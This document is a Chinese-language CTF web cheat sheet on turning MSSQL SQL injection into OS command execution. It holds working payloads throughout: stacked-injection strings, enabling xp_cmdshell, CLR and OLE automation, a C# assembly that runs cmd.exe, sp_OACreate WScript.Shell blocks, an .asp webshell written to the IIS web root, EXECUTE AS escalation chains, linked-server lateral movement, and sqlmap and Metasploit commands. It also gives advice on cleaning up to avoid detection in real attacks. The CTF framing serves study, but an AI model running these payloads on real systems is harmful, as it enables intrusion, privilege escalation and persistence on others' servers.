---
title: "CTF Web - MSSQL CLR 程序集与 OLE 自动化"
categories: ["web"]
topics:
  - "sp_configure 的 clr enabled 与 Ole Automation Procedures"
  - "CREATE ASSEMBLY 与 PERMISSION_SET、EXECUTE AS"
  - "sp_OACreate 调 WScript.Shell 执行命令"
  - "xp_cmdshell 的启用条件与替代路线"
  - "堆叠注入、错误码回显与版本差异"
signals:
  - "错误 Msg 15281 SQL Server blocked access to procedure 'sys.xp_cmdshell'"
  - "错误 Msg 229 The EXECUTE permission was denied on the object 'xp_cmdshell'"
  - "报错含 Microsoft OLE DB Provider for SQL Server 或 ODBC SQL Server Driver"
  - "报错原文 Conversion failed when converting the varchar value"
  - "WAITFOR DELAY '0:0:5' 造成稳定 5 秒延迟"
  - "响应头 Server: Microsoft-IIS/10.0 或路径后缀为 .aspx"
  - "SELECT @@VERSION 返回 Microsoft SQL Server 2019 (RTM)"
load_when: "目标确认是 MSSQL、注入可堆叠，需要判断 xp_cmdshell/CLR/OLE 哪条命令执行路线可用时加载本文"
---

# CTF Web - MSSQL CLR 程序集与 OLE 自动化

> **适用版本**：SQL Server 2005–2022（xp_cmdshell 自 2005 起默认禁用；clr enabled 默认 0；clr strict security 自 2017 起默认 1；Azure SQL Database 不支持 CLR/OLE/xp_cmdshell）
> **最后更新**：2026-12-13
> **覆盖**：三把 sp_configure 开关、xp_cmdshell 权限门、CREATE ASSEMBLY 与权限集、sp_OACreate 命令执行、EXECUTE AS 提权链、错误码与版本差异
> **参考**：Microsoft Learn（sp_configure、CREATE ASSEMBLY、CLR 集成安全性、sp_OACreate、xp_cmdshell）、PowerUpSQL、sqlmap

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到 `Msg 15281` 且文本是 `SQL Server blocked access to procedure 'sys.xp_cmdshell' of component 'xp_cmdshell'`，说明是 MSSQL 且 xp_cmdshell 被关闭，但注入已到可执行 EXEC 的层级。
- 看到 `Msg 229` 与 `The EXECUTE permission was denied on the object 'xp_cmdshell', database 'mssqlsystemresource', schema 'sys'`，说明开关可能已开但当前登录不是 sysadmin——这两种失败的解法完全不同。
- 看到 `Microsoft OLE DB Provider for SQL Server` 或 `ODBC SQL Server Driver`，说明是 MSSQL 原生驱动，通常支持堆叠查询。
- 看到 `Conversion failed when converting the varchar value 'Microsoft SQL Server 2019' to data type int`，说明错误注入直接成功，版本已经回显。
- 看到 `Incorrect syntax near ';'`，说明驱动或权限层禁止堆叠，只能走 UNION/子查询。
- 看到 `WAITFOR DELAY '0:0:5'` 出现稳定 5 秒延迟，说明当前语句可执行且时间盲注可用。
- 看到响应头 `Server: Microsoft-IIS/10.0` 加 `.aspx` 后缀，说明 .NET 生态，后端极可能是 MSSQL。
- 看到参数报 `Unclosed quotation mark after the character string`，说明单引号注入点确认，且是 MSSQL 的典型引号错误。
- 看到 `SELECT @@VERSION` 能返回 `Microsoft SQL Server 2019 (RTM-CU18)`，说明已有语句执行能力，只差权限。
- 看到应用连接串里 `User Id=sa` 或报错带 `Login failed for user 'sa'`，说明目标用高权账号连库，成功率大幅提升。

判读之后按下表决定下一步：

- 看到 `Msg 15281` → 不要反复试 xp_cmdshell，先查 `sys.configurations` 的 `value_in_use` 和当前角色，再决定是否走 CLR/OLE。
- 看到 `Msg 229` → 说明开关状态未知但权限不足，先 `IS_SRVROLEMEMBER('sysadmin')`，再找 IMPERSONATE 或 EXECUTE AS OWNER 的机会。
- 看到 `clr enabled = 1` 且是 sysadmin → 直接 `CREATE ASSEMBLY ... PERMISSION_SET = UNSAFE`，这是最稳的命令执行。
- 看到 2017+ 且 `clr strict security = 1` → CREATE ASSEMBLY 会被当成 UNSAFE 并要求签名，改用 `sp_configure 'clr strict security', 0` 或 TRUSTWORTHY。
- 看到 `Ole Automation Procedures = 1` 且 sysadmin → 走 `sp_OACreate 'WScript.Shell'`，比 CLR 更省事，不需要编译 DLL。
- 看到 `Ad Hoc Distributed Queries = 1` → `OPENROWSET` 可以打内网其他实例做横向。
- 看到 SQL Server Agent 在跑 → `sp_add_job` + `CmdExec` 是第三条命令执行路线，绕过 xp_cmdshell 禁用。
- 看到目标是 Azure SQL Database（`SERVERPROPERTY('Edition')` 含 `Azure`）→ CLR/OLE/xp_cmdshell 全部不可用，只能做数据层攻击。

### 补测顺序（按序执行，命中即止）

1. `SELECT @@VERSION, SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin');` 一次拿版本、登录名、sysadmin 判定。
2. `SELECT name, value_in_use FROM sys.configurations WHERE name IN ('xp_cmdshell','clr enabled','clr strict security','Ole Automation Procedures','Ad Hoc Distributed Queries');` 四条开关一次看完。
3. `SELECT * FROM fn_my_permissions(NULL,'SERVER');` 拿当前登录在服务器级的显式权限。
4. `EXEC sp_configure 'show advanced options';` 确认能否读高级选项（能读通常也能改，取决于角色）。
5. `SELECT * FROM sys.assemblies;` 判断是否已有可复用的 CLR 程序集，避免自己编译。
6. `SELECT is_trustworthy_on, owner_sid FROM sys.databases WHERE name=DB_NAME();` 判断 TRUSTWORTHY 与库属主，决定 EXECUTE AS OWNER 路线是否成立。

## 核心知识点

### sp_configure 与三把开关

- `xp_cmdshell`、`clr enabled`、`Ole Automation Procedures` 三者都是 advanced option，读取或修改前通常要先 `sp_configure 'show advanced options', 1; RECONFIGURE;`。
- 修改任何一项都需要 `ALTER SETTINGS` 服务器级权限，`sysadmin` 与 `serveradmin` 隐式具备，普通登录没有。
- 一次看全：`SELECT name, value_in_use, is_advanced FROM sys.configurations WHERE name IN ('xp_cmdshell','clr enabled','clr strict security','Ole Automation Procedures','Ad Hoc Distributed Queries');`。
- `value` 是配置值，`value_in_use` 是生效值；改完不 `RECONFIGURE` 就只看得到 `value` 变化，`value_in_use` 仍是旧值。
- 部分选项需要 `RECONFIGURE WITH OVERRIDE`（例如越过合法性检查的 `min server memory`），普通提权场景用不上。
- `clr enabled` 默认 0；开启后需 `RECONFIGURE` 才生效，且不需要重启服务。
- `Ole Automation Procedures` 默认 0；它同时控制 `sp_OACreate`/`sp_OAMethod` 等一整组过程。
- `xp_cmdshell` 自 SQL Server 2005 起默认 0（2000 默认开启，这是最古老的版本差异）。
- `clr strict security` 自 SQL Server 2017 引入，默认 1，会让所有程序集按 UNSAFE 对待并要求签名或 TRUSTWORTHY。
- 改开关会写进错误日志与默认跟踪，实战中优先找已开启的实例，而不是硬改配置。

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'clr enabled', 1;           RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
-- 2017+ 若坚持用未签名程序集，需要临时关掉严格模式（会留下明显痕迹）
EXEC sp_configure 'clr strict security', 0;   RECONFIGURE;
SELECT name, value, value_in_use FROM sys.configurations
 WHERE name IN ('clr enabled','Ole Automation Procedures','xp_cmdshell','clr strict security');
```

### xp_cmdshell 的启用条件与替代

- 启用链：`sp_configure 'show advanced options',1` → `RECONFIGURE` → `sp_configure 'xp_cmdshell',1` → `RECONFIGURE`，任何一步缺权限都会停在对应报错。
- 执行 `EXEC xp_cmdshell 'whoami';` 需要 sysadmin，或对 `mssqlsystemresource.sys.xp_cmdshell` 有 EXECUTE 授权（很少见）。
- 默认以 SQL Server 服务账户身份运行；若配置了 `##xp_cmdshell_proxy_account##` 凭据，则以该代理账户运行。
- Windows 认证登录且具备 sysadmin 时，`xp_cmdshell` 可能继承客户端令牌（取决于 `sys.dm_exec_requests` 上下文），SQL 登录则固定服务账户。
- 输出是结果集形式（每行一列 `output`），`EXEC xp_cmdshell 'whoami'` 直接回显；长输出会被截断，用 `> C:\tmp\o.txt` 落盘更稳。
- 关闭状态下 `Msg 15281` 是「组件被关」，`Msg 229` 是「权限不够」，先分清再决定是改配置还是提权。
- 不可用时的四条替代：`sp_OACreate`（OLE）、`CREATE ASSEMBLY`（CLR）、SQL Agent 的 CmdExec 作业、`OPENROWSET` 打另一台实例。
- `xp_cmdshell` 需要 `xp_cmdshell` 扩展存储过程 DLL 存在，某些精简安装（如 Express 的极简部署）可能缺失。
- 执行结果受 `xp_cmdshell` 的 `NO_OUTPUT` 影响，`EXEC xp_cmdshell 'cmd', NO_OUTPUT` 不返回任何行，适合做无回显操作。
- 蓝队检测点集中在 `sys.configurations` 变更与 `xp_cmdshell` 调用，CTF 里不用管，真实场景要注意清理。

### CREATE ASSEMBLY 与 PERMISSION_SET

- 三种权限集：`SAFE`（默认，仅库内计算，无外部访问）、`EXTERNAL_ACCESS`（可访问文件/注册表/网络）、`UNSAFE`（可调非托管代码，等价于完全信任）。
- `CREATE ASSEMBLY x FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;` 用二进制字面量直接加载，不需要先落盘。
- 也可以用路径：`CREATE ASSEMBLY x FROM 'C:\temp\x.dll' WITH PERMISSION_SET = UNSAFE;`，要求服务账户对该路径可读。
- 加载后必须用 `CREATE PROCEDURE ... AS EXTERNAL NAME [程序集].[命名空间.类].[方法]` 暴露成 T-SQL 可调用对象。
- 方法必须是 `public static`，参数与返回值要能映射到 SQL 类型；签名不匹配报找不到方法。
- `EXTERNAL_ACCESS`/`UNSAFE` 在 2005/2008 上要求程序集有强名称签名，并有一个从签名证书/非对称密钥创建的登录具备对应权限。
- 2017+ 在 `clr strict security = 1` 下忽略 `PERMISSION_SET`，一律按 `UNSAFE` 处理，并同样要求签名或 `TRUSTWORTHY ON`。
- `TRUSTWORTHY ON` 的前提是数据库属主具备 `UNSAFE ASSEMBLY` 权限，否则开了也没用。
- .NET Framework 版本必须匹配：2005/2008 用 CLR 2.0，2012+ 用 CLR 4.0；用错版本报程序集加载失败。
- 已加载程序集可用 `SELECT name, permission_set_desc FROM sys.assemblies;` 与 `sys.assembly_files` 的 `content` 列枚举，后者还能把 DLL 原样导出。

```csharp
// 编译: csc /target:library /out:C:\temp\SqlExec.dll SqlExec.cs
using System;
using System.Diagnostics;
using System.Text;
public class SqlExec {
    public static string Run(string cmd) {
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
        psi.RedirectStandardOutput = true; psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        using (Process p = Process.Start(psi)) {
            string o = p.StandardOutput.ReadToEnd(); p.WaitForExit(); return o;
        }
    }
}
```

### OLE 自动化：sp_OACreate 到 WScript.Shell

- `sp_OACreate` 需要 `Ole Automation Procedures = 1` 且调用者是 sysadmin，两个条件缺一不可。
- 创建对象：`EXEC sp_OACreate 'WScript.Shell', @obj OUTPUT;`，`@obj` 是 `int` 型句柄，用完要 `sp_OADestroy`。
- 直接执行：`EXEC sp_OAMethod @obj, 'Run', NULL, 'cmd /c whoami > C:\inetpub\wwwroot\o.txt';`，`Run` 无返回值所以第三参数传 NULL。
- 要回显用 `Exec`：`EXEC sp_OAMethod @obj, 'Exec', @p OUTPUT, 'cmd /c whoami';` 得到进程对象。
- 再取属性：`EXEC sp_OAGetProperty @p, 'StdOut', @s OUTPUT;` 然后 `EXEC sp_OAMethod @s, 'ReadAll', @r OUTPUT;`。
- `WScript.Shell` 的 `Run(cmd, windowStyle, waitOnReturn)` 第三参数为 `true` 时会同步等待，适合需要顺序执行的场景。
- 其他可用对象：`Shell.Application`（`ShellExecute` 起进程）、`Scripting.FileSystemObject`（读写文件）、`MSXML2.XMLHTTP` 或 `WinHttp.WinHttpRequest.5.1`（从数据库主机发 HTTP，天然 SSRF）。
- `WbemScripting.SWbemLocator` 可连 WMI，`WinNT://` 提供者可以操作本地账户，属高危组合。
- OLE 对象运行在 SQL Server 服务账户上下文，不是调用者上下文；服务账户若是 `LocalSystem`，命令即为 SYSTEM。
- 失败时用 `EXEC sp_OAGetErrorInfo @obj, @src OUTPUT, @desc OUTPUT;` 拿 HRESULT 与描述，比猜报错快。
- 权限集/策略层也可能整体禁用 OLE（`Ole Automation Procedures` 被组策略锁定），此时 `sp_OACreate` 直接报组件关闭。

```sql
DECLARE @sh int, @p int, @s int, @out varchar(8000);
EXEC sp_OACreate 'WScript.Shell', @sh OUTPUT;
EXEC sp_OAMethod @sh, 'Exec', @p OUTPUT, 'cmd /c whoami & ipconfig';
EXEC sp_OAGetProperty @p, 'StdOut', @s OUTPUT;
EXEC sp_OAMethod @s, 'ReadAll', @out OUTPUT;
SELECT @out;
EXEC sp_OADestroy @sh;
```

### EXECUTE AS 与权限提升链

- `EXECUTE AS LOGIN = 'sa'` 需要目标登录上的 `IMPERSONATE` 权限，sysadmin 隐式具备；执行后 `ORIGINAL_LOGIN()` 仍是原登录。
- `EXECUTE AS USER = 'dbo'` 切到数据库用户上下文，跨库时不自动继承服务器级权限，这是最常见的误判点。
- 存储过程上的 `WITH EXECUTE AS OWNER` 让过程以属主身份运行；若属主是 `dbo` 且库属主是 sysadmin，过程内即可启用 xp_cmdshell。
- `EXECUTE AS OWNER` 要真正提权，通常需要数据库 `TRUSTWORTHY ON`，否则跨库/跨服务器权限会被切断（报权限错而非语法错）。
- `REVERT` 回上一层；嵌套 `EXECUTE AS` 时上下文栈是后进先出，`REVERT` 次数不够会留在错误上下文里。
- `SELECT ORIGINAL_LOGIN(), SUSER_SNAME(), USER_NAME();` 三个函数分别给原始登录、当前服务器主体、当前数据库用户，是判断「现在以谁在跑」的唯一可靠方式。
- 经典链：低权用户 → 找到属主为 dbo 且 `EXECUTE AS OWNER` 的过程 → 过程内 `EXEC sp_configure 'xp_cmdshell',1` → `RECONFIGURE` → `EXEC xp_cmdshell 'whoami'`。
- 该链的失败点通常在 `TRUSTWORTHY`：库不信任时，过程内的服务器级操作会以「服务器主体不存在」或权限不足失败。
- `IMPERSONATE` 权限可以用 `SELECT * FROM sys.server_permissions WHERE permission_name='IMPERSONATE';` 枚举，找可冒充的高权登录。
- 12+ 的 `EXECUTE AS` 受 `sys.dm_exec_session_wait_stats` 一类审计影响较小，但会在 `sys.dm_exec_sessions` 里留下 `original_login_name` 差异，取证可见。

### 权限判定、版本差异与错误码

- `IS_SRVROLEMEMBER('sysadmin')` 返回 1/0/NULL，NULL 表示无法判断（通常是登录不存在）。
- `HAS_PERMS_BY_NAME(NULL, NULL, 'CONTROL SERVER')` 是更细的判定，`CONTROL SERVER` 覆盖绝大多数服务器级操作。
- `SELECT * FROM fn_my_permissions(NULL,'SERVER');` 列出当前登录的显式服务器权限，比角色判定更准。
- `SUSER_SNAME()` 是登录名，`USER_NAME()` 是当前库的数据库用户，`ORIGINAL_LOGIN()` 是会话最初登录，三者组合能还原权限链。
- `SERVERPROPERTY('ProductVersion')` 给主版本号（如 15.0.x = 2019），`SERVERPROPERTY('Edition')` 区分 Enterprise/Express/Azure。
- `SERVERPROPERTY('IsIntegratedSecurityOnly')` 为 1 表示仅 Windows 认证，`sa` 不可用，攻击面转向域内提权。
- 版本差异要记牢：2000 的 xp_cmdshell 默认开；2005+ 默认关；2017+ 的 CLR 严格模式；2022 没有新增可执行面，但补丁层级影响已有扩展。
- Azure SQL Database 没有任何主机级执行能力：无 xp_cmdshell、无 CLR、无 OLE、无跨库查询，`sp_configure` 也不存在。
- 堆叠注入是 MSSQL 的天然优势：`;` 后可接任意语句，`--` 注释掉尾部，`/* */` 做嵌套注释绕过简单过滤。
- 错误回显是最省事的通道：`CONVERT(int, @@version)`、`CONVERT(int,(SELECT TOP 1 name FROM sys.databases))` 都能把字符串塞进错误文本。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 已是 sysadmin 且 xp_cmdshell 开 | `value_in_use=1` 且 `IS_SRVROLEMEMBER=1` | `EXEC xp_cmdshell 'whoami'`，最短路径 |
| 是 sysadmin 但开关全关 | 三个 `value_in_use` 都是 0 | 先用 CLR（不动全局配置），或改 `Ole Automation` |
| 不是 sysadmin | `IS_SRVROLEMEMBER('sysadmin')=0` | 找 `IMPERSONATE`、`EXECUTE AS OWNER`、`TRUSTWORTHY` |
| 2017+ 且严格 CLR | `clr strict security=1` | 签名程序集 / TRUSTWORTHY / 临时关严格模式 |
| 只有 `EXECUTE` 权限 | `fn_my_permissions` 只有 `EXECUTE` | 找该过程的属主与 `EXECUTE AS` 设置 |
| 目标是 Azure SQL | `Edition` 含 `Azure` | 放弃主机执行，转数据窃取与跨库（也基本没有） |

## 攻击链与解题流程

### Step 1 确认 MSSQL 与堆叠能力

**目的**：确定数据库类型、注入形态与能否多语句，决定后面走 EXEC 还是只能 UNION。

**命令**：`';WAITFOR DELAY '0:0:3'--` 与 `' UNION SELECT @@VERSION,NULL--` 各打一次，观察延迟与列数。

**失败分支**：`WAITFOR` 无延迟说明注入点不在可执行上下文，改 `CONVERT(int,@@version)` 走错误回显；UNION 列数不符就 `ORDER BY n` 二分；分号被驱动禁用就退到 `EXEC('...')` 动态 SQL（MSSQL 的 `EXEC` 可以执行字符串，且不需要堆叠）。

### Step 2 判定权限与三把开关

**目的**：一次拿到「是不是 sysadmin」与「哪条路已经开着」，避免在关闭的组件上反复撞 `Msg 15281`。

**命令**：`';SELECT IS_SRVROLEMEMBER('sysadmin'), (SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'), (SELECT value_in_use FROM sys.configurations WHERE name='clr enabled'), (SELECT value_in_use FROM sys.configurations WHERE name='Ole Automation Procedures')--`

**失败分支**：`sys.configurations` 不可读（权限不足）就改 `EXEC sp_configure 'xp_cmdshell';` 单条探；仍不可读就盲试 `EXEC xp_cmdshell 'whoami'` 看返回 `Msg 15281` 还是 `Msg 229`，用错误码反推状态。

### Step 3 选一条执行路线并验证回显

**目的**：在 CLR / OLE / xp_cmdshell / Agent 四条路线里选成本最低且已具备条件的一条。

**命令**：`';EXEC sp_OACreate 'WScript.Shell',@o OUTPUT;EXEC sp_OAMethod @o,'Run',NULL,'cmd /c whoami>C:\inetpub\wwwroot\o.txt'--`

**失败分支**：`sp_OACreate` 报组件关闭就去开 `Ole Automation Procedures`（需 sysadmin）；开不了就 `CREATE ASSEMBLY`（需 `clr enabled`）；两条都不行再看 SQL Agent 是否在跑，用 `sp_add_job` 的 CmdExec 子系统。

### Step 4 落地稳定命令执行

**目的**：把一次性验证变成可反复调用的通道，避免每次都靠盲写文件。

**命令**：

```sql
-- 路线 A：CLR 程序集（一次加载，长期可用）
CREATE ASSEMBLY SqlExec FROM 0x4D5A90000300000004000000FFFF0000... 
  WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE dbo.sp_exec @cmd nvarchar(4000)
  AS EXTERNAL NAME SqlExec.[SqlExec].[Run];
EXEC dbo.sp_exec 'whoami & hostname';
-- 路线 B：OLE 直接写文件再读
DECLARE @o int; EXEC sp_OACreate 'Scripting.FileSystemObject', @o OUTPUT;
EXEC sp_OAMethod @o, 'CreateTextFile', NULL, 'C:\inetpub\wwwroot\s.asp', 1;
```

**失败分支**：`CREATE ASSEMBLY` 报未授权 PERMISSION_SET 就改用签名或 `TRUSTWORTHY ON`；`clr enabled=0` 且改不了就转 Agent 作业；程序集加载报 Framework 版本错就按目标版本重编（2012+ 用 .NET 4.x）。

### Step 5 横向与持久化

**目的**：从单实例扩到域内或内网其他实例，并留下可复用的入口。

**命令**：`';EXEC sp_addlinkedserver 'x','','SQLNCLI','10.0.0.9';EXEC sp_addlinkedsrvlogin 'x','false',NULL,'sa','pass';SELECT * FROM OPENQUERY(x,'select @@version')--`

**失败分支**：`sp_addlinkedserver` 需 sysadmin，权限不足就 `OPENROWSET('SQLNCLI','server=...;uid=...;pwd=...','select 1')`（需 `Ad Hoc Distributed Queries`）；都没有就用 Step 4 的命令在主机上跑 `net use`、读 `web.config` 里的连接串，从应用层横向。

## 常见变体与绕过

- **堆叠注入直落 EXEC**：`;EXEC xp_cmdshell '...'--` 一条语句完成；判据是响应里出现 `output` 列与命令结果。
- **EXEC 动态 SQL 绕堆叠限制**：`;EXEC('EXEC xp_cmdshell ''whoami''')`；判据是分号被过滤但 `EXEC('...')` 仍生效。
- **错误回显带数据**：`CONVERT(int, @@version)` 把字符串塞进错误；判据是报错文本里出现版本号或库名。
- **CLR 二进制字面量加载**：`CREATE ASSEMBLY FROM 0x4D5A...` 不需要写文件；判据是 `sys.assemblies` 里出现新行且 `PERMISSION_SET_DESC=UNSAFE`。
- **OLE 无回显落文件**：`WScript.Shell.Run` 把输出重定向到 web 目录；判据是 HTTP 直接访问该文件拿到 `nt authority\system`。
- **FileSystemObject 写 webshell**：不依赖 xp_cmdshell 就能写 `.asp/.aspx`；判据是目标路径出现新文件且能被 IIS 解析。
- **MSXML2.XMLHTTP 打内网**：从数据库主机发起 HTTP，绕过 Web 层出网限制；判据是内网服务日志出现数据库主机 IP。
- **SQL Agent CmdExec 作业**：`sp_add_jobstep @subsystem=N'CMDEXEC'`；判据是 `msdb.dbo.sysjobhistory` 出现成功记录。
- **EXECUTE AS OWNER 提权**：低权用户执行 dbo 属主的过程；判据是过程内 `SUSER_SNAME()` 返回 `dbo`/`sa` 而非调用者。
- **TRUSTWORTHY 开关**：`ALTER DATABASE x SET TRUSTWORTHY ON` 让跨库权限成立；判据是 `sys.databases.is_trustworthy_on=1` 且原本报权限错的 CLR 调用成功。
- **链接服务器横向**：`sp_addlinkedserver` + `OPENQUERY` 打下一台实例；判据是 `OPENQUERY(x,'select @@servername')` 返回另一台机器名。

## 工具与脚本模板

- `sqlcmd -S 10.0.0.5 -U sa -P pass -Q "SELECT @@VERSION"`：最轻量的单语句执行，验证连通与版本。
- `sqlcmd -S host -U sa -P pass -Q "EXEC xp_cmdshell 'whoami'"`：最短的命令执行验证，失败时直接给 15281/229。
- `impacket-mssqlclient 'DOMAIN/user:pass@10.0.0.5' -windows-auth`：Windows 认证交互式 shell，支持 `enable_xp_cmdshell` 等快捷命令。
- `sqlmap -r req.txt -p id --dbms=mssql --level 5 --risk 3`：显式 DBMS，避免把 MSSQL 报错误判成别的库。
- `sqlmap -r req.txt -p id --os-shell`：需要 sysadmin，底层走 xp_cmdshell，失败会回显 15281/229。
- `sqlmap -r req.txt -p id --os-pwn`：CLR 路线，加载 .NET 程序集做反弹，权限要求更高。
- `nmap -p 1433 -sV --script ms-sql-info,ms-sql-empty-password <host>`：版本、实例名与空口令一次拿。
- `nxc mssql 10.0.0.5 -u sa -p pass -q "select @@version"`：批量验证与命令执行，适合多目标。
- `PowerUpSQL: Get-SQLQuery -Instance host -Query "select @@version"`：PowerShell 生态，批量枚举实例与配置。
- `PowerUpSQL: Invoke-SQLOSCmd -Instance host -Command whoami -RawResults`：自动选 xp_cmdshell/OLE/CLR 路线执行。
- `msfconsole -q -x "use auxiliary/admin/mssql/mssql_sql; set RHOSTS <host>; run"`：读库信息与哈希。
- `msfconsole -q -x "use exploit/windows/mssql/mssql_clr_payload; set RHOSTS <host>; run"`：现成的 CLR 载荷模块。

```python
#!/usr/bin/env python3
# 依赖: pip install pymssql
import pymssql, sys
host, user, pwd = sys.argv[1], sys.argv[2], sys.argv[3]
con = pymssql.connect(server=host, user=user, password=pwd, timeout=10)
cur = con.cursor()
def q(sql):
    try:
        cur.execute(sql)
        return cur.fetchall() if cur.description else "ok"
    except Exception as e:
        return "[err] " + str(e).splitlines()[0]
print(q("select @@version, suser_sname(), is_srvrolemember('sysadmin')"))
print(q("select name, value_in_use from sys.configurations where name in "
        "('xp_cmdshell','clr enabled','clr strict security','Ole Automation Procedures')"))
for probe in ["exec xp_cmdshell 'whoami'",
              "declare @o int; exec sp_OACreate 'WScript.Shell',@o output; select 'ole-ok'"]:
    print(probe, "=>", q(probe))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `Msg 15281` 反复出现 | 组件被关，改配置又没权限 | 先 `sys.configurations` 看 `value_in_use`，无 sysadmin 就转 IMPERSONATE 路线 |
| `Msg 229` 但开关显示已开 | 有开关无权限，或权限在 `mssqlsystemresource` 上 | 查 `fn_my_permissions`，找 EXECUTE AS OWNER 或链接服务器 |
| `CREATE ASSEMBLY` 报未授权 PERMISSION_SET | 2017+ 严格模式或缺少签名 | 关 `clr strict security`、开 `TRUSTWORTHY`，或用签名程序集 |
| 程序集加载报 Framework 版本错 | DLL 用 .NET 2.0/4.x 编译错配 | 按目标版本重编，2012+ 用 .NET 4.x |
| `sp_OACreate` 报组件关闭 | `Ole Automation Procedures=0` 或无 sysadmin | 改配置，或退回 CLR/Agent 路线 |
| `sp_OAMethod 'Run'` 没有输出 | `Run` 本身不返回 stdout | 改用 `Exec` + `StdOut` + `ReadAll` |
| `EXECUTE AS LOGIN='sa'` 报权限错 | 缺目标登录的 IMPERSONATE | 找 `sys.server_permissions` 里已有的可冒充对象 |
| 输出被截断 | xp_cmdshell/`sp_OAGetProperty` 的字符串上限（8000） | 命令重定向到文件再分段读，或 CLR 返回 `nvarchar(max)` |

- 验证：`SELECT IS_SRVROLEMEMBER('sysadmin')` 返回 1，且 `EXEC xp_cmdshell 'whoami'` 不报 15281/229，才算最短路径成立。
- 验证：`SELECT name, permission_set_desc FROM sys.assemblies` 出现自己的程序集，且 `EXEC dbo.sp_exec 'whoami'` 返回 `nt authority\system`，才算 CLR 路线成功。
- 验证：`sp_OAGetErrorInfo` 无输出且 `ReadAll` 返回非空字符串，才算 OLE 回显链路打通（空串通常是没取 `StdOut`）。
- 验证：`SELECT ORIGINAL_LOGIN(), SUSER_SNAME()` 在过程内外不同，才算 `EXECUTE AS` 真正生效。
- 验证：`SELECT is_trustworthy_on FROM sys.databases WHERE name=DB_NAME()` 为 1，且原本失败的跨库调用成功，才算 TRUSTWORTHY 路线成立。

## 进阶方向

- 在 2008/2012/2017/2022 四个版本上对同一份 C# DLL 做加载对比，记录 `clr strict security` 与 Framework 版本带来的报错差异。
- 验证 `sp_OACreate` 在服务账户为 `LocalSystem`、`NetworkService`、自定义域账户三种情况下 `whoami` 的输出差异。
- 研究 `EXECUTE AS OWNER` + `TRUSTWORTHY` 的组合边界：什么情况下过程内能改服务器级配置，什么情况下被静默降权。
- 测试 `CREATE ASSEMBLY` 之后 `sys.assembly_files.content` 能否原样导出 DLL，作为「从库里取载荷」的取证/复用路径。
- 分析 SQL Agent CmdExec 与 xp_cmdshell 的检测差异（作业历史表、`sysjobhistory`），建立绕过思路。
- 研究 `OPENROWSET` 在 `Ad Hoc Distributed Queries` 关闭时的替代（链接服务器、`BULK INSERT` 读文件）。
- 对比 Azure SQL Database 与 SQL Server 在 `sys.configurations`、`sp_configure`、CLR 上的可见性差异，验证云端目标的实际攻击面。

## 参考来源

- Microsoft Learn：clr enabled 服务器配置选项 — https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/clr-enabled-server-configuration-option （访问于 2026-12-13）
- Microsoft Learn：CREATE ASSEMBLY (Transact-SQL) — https://learn.microsoft.com/en-us/sql/t-sql/statements/create-assembly-transact-sql （访问于 2026-12-13）
- Microsoft Learn：CLR Integration Code Access Security — https://learn.microsoft.com/en-us/sql/relational-databases/clr-integration/security/clr-integration-code-access-security （访问于 2026-12-13）
- Microsoft Learn：sp_OACreate (Transact-SQL) — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-oacreate-transact-sql （访问于 2026-12-13）
- Microsoft Learn：Ole Automation Procedures 服务器配置选项 — https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ole-automation-procedures-server-configuration-option （访问于 2026-12-13）
- Microsoft Learn：xp_cmdshell (Transact-SQL) — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql （访问于 2026-12-13）
- PowerUpSQL 项目仓库 — https://github.com/NetSPI/PowerUpSQL （访问于 2026-12-13）
- Impacket 项目仓库（mssqlclient.py） — https://github.com/fortra/impacket （访问于 2026-12-13）
- sqlmap 项目仓库 — https://github.com/sqlmapproject/sqlmap （访问于 2026-12-13）
